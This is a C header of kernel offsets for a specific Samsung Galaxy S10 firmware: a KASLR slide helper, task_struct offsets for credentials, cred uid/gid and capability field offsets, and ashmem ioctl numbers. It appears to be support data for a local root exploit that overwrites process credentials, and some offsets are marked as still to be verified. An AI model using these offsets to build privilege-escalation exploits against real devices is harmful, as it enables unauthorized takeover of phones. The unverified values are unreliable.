#ifndef S10_KOFFSETS_H
#define S10_KOFFSETS_H
#include <stdint.h>
#include "offsets_s10_g973u1ueu9ixe1.h"

/*
 * Derived / runtime-computed addresses.
 * The closed s10phys stores slide in g_slide and computes runtime VA as
 * link_addr + slide. For this S10 build the observed slide is KASLR physical
 * misalignment (32KB aligned, 0..0x1f8000) and tracefs oracle confirms it.
 */
static inline uint64_t kaddr(uint64_t link_addr, uint64_t slide) {
    return link_addr + slide;
}

/* Samsung 4.14.190 task_struct layout (from vmlinux disassembly) */
#define TASK_PID_OFF            UINT64_C(0x728)  /* FILL/verify: from pid/tgid access pattern */
#define TASK_TGID_OFF           UINT64_C(0x72c)  /* FILL/verify */
#define TASK_REAL_CRED_OFF      UINT64_C(0x850)  /* confirmed: commit_creds reads [current+0x850] */
#define TASK_CRED_OFF           UINT64_C(0x858)  /* confirmed: commit_creds compares [current+0x858] */
#define TASK_COMM_OFF           UINT64_C(0x920)  /* confirmed: __set_task_comm uses task+0x920 */
#define TASK_MM_OFF             UINT64_C(0x5f8)  /* confirmed: get_task_mm reads [task+0x5f8] */
#define TASK_TASKS_NEXT_OFF     UINT64_C(0x6a0)  /* FILL: verify (Samsung 4.14 may vary) */
#define TASK_GROUP_LEADER_OFF   UINT64_C(0x6e8)  /* confirmed: __task_pid_nr_ns uses [task+0x6e8] */
#define TASK_PID_LINKS_OFF      UINT64_C(0x720)  /* confirmed: __task_pid_nr_ns/find_task_by_vpid use 0x720 */

/* cred */
#define CRED_UID_OFF            0x04
#define CRED_GID_OFF            0x08
#define CRED_SUID_OFF           0x0c
#define CRED_SGID_OFF           0x10
#define CRED_EUID_OFF           0x14
#define CRED_EGID_OFF           0x18
#define CRED_FSUID_OFF          0x1c
#define CRED_FSGID_OFF          0x20
#define CRED_SECUREBITS_OFF     0x24
#define CRED_CAP_INH_OFF        0x28
#define CRED_CAP_PERM_OFF       0x30
#define CRED_CAP_EFF_OFF        0x38
#define CRED_CAP_BSET_OFF       0x40
#define CRED_CAP_AMB_OFF        0x48

/* ashmem ioctl numbers (arm64) */
#define ASHMEM_SET_NAME         0x41007701u
#define ASHMEM_GET_NAME         0x81007702u
#define ASHMEM_SET_SIZE         0x40087703u
#define ASHMEM_GET_SIZE         0x00007704u

#endif
